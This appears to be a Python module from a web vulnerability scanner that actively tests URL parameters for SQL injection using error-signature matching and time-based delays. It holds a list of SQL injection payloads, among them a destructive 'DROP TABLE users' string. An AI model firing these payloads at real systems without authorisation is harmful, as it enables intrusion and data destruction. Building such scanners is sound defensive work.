import re
import httpx
from modules.scanner.base_check import BaseCheck, CheckResult

SQLI_ERROR_PATTERNS = [
    (r"you have an error in your sql syntax", "MySQL"),
    (r"ORA-\d{5}", "Oracle"),
    (r"pg_query\(\): Query failed", "PostgreSQL"),
    (r"Microsoft OLE DB Provider for SQL Server", "MSSQL"),
    (r"sqlite3\.OperationalError", "SQLite"),
    (r"Unclosed quotation mark after", "MSSQL"),
]

SQLI_PAYLOADS = [
    "'",
    "''",
    "1' OR '1'='1",
    "1'' OR 1=1--",
    "1' OR '1'='1' --",
    "1' AND 1=1--",
    "1' AND 1=2--",
    "1; DROP TABLE users--",
    "1 UNION SELECT NULL--",
    "1' UNION SELECT NULL, NULL--",
    "1' AND SLEEP(5)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "' OR SLEEP(5)='",
    "1' ORDER BY 100--",
]


class SQLiCheck(BaseCheck):
    name = "active_sqli"

    async def run(self, base_request: dict, target_params: list[str]) -> list[CheckResult]:
        results = []
        async with httpx.AsyncClient(verify=False, timeout=15) as client:
            for param in target_params:
                for payload in SQLI_PAYLOADS:
                    modified = self._inject_payload(base_request, param, payload)
                    try:
                        resp = await client.request(**modified)
                        for pattern, db_type in SQLI_ERROR_PATTERNS:
                            if re.search(pattern, resp.text, re.IGNORECASE):
                                results.append(CheckResult(
                                    param=param,
                                    triggered=True,
                                    severity="high",
                                    title=f"SQL Injection detected ({db_type})",
                                    description=f"Parameter '{param}' is vulnerable to error-based SQL injection.",
                                    evidence=f"Payload: {payload}\nDatabase: {db_type}",
                                    remediation="Use parameterised queries / prepared statements.",
                                    cwe="CWE-89",
                                ))
                    except httpx.TimeoutException:
                        if "SLEEP" in payload or "WAITFOR" in payload:
                            results.append(CheckResult(
                                param=param,
                                triggered=True,
                                severity="high",
                                title="Possible blind time-based SQL Injection",
                                description=f"Parameter '{param}' caused a timeout with payload: {payload}",
                                evidence=f"Request timed out after 15s with payload: {payload}",
                                remediation="Use parameterised queries.",
                                cwe="CWE-89",
                            ))
                    except Exception:
                        continue
        return results

    def _inject_payload(self, base: dict, param: str, payload: str) -> dict:
        import copy
        import urllib.parse
        req = copy.deepcopy(base)
        parsed = urllib.parse.urlparse(req["url"])
        params = dict(urllib.parse.parse_qsl(parsed.query))
        params[param] = payload
        req["url"] = parsed._replace(query=urllib.parse.urlencode(params)).geturl()
        return req
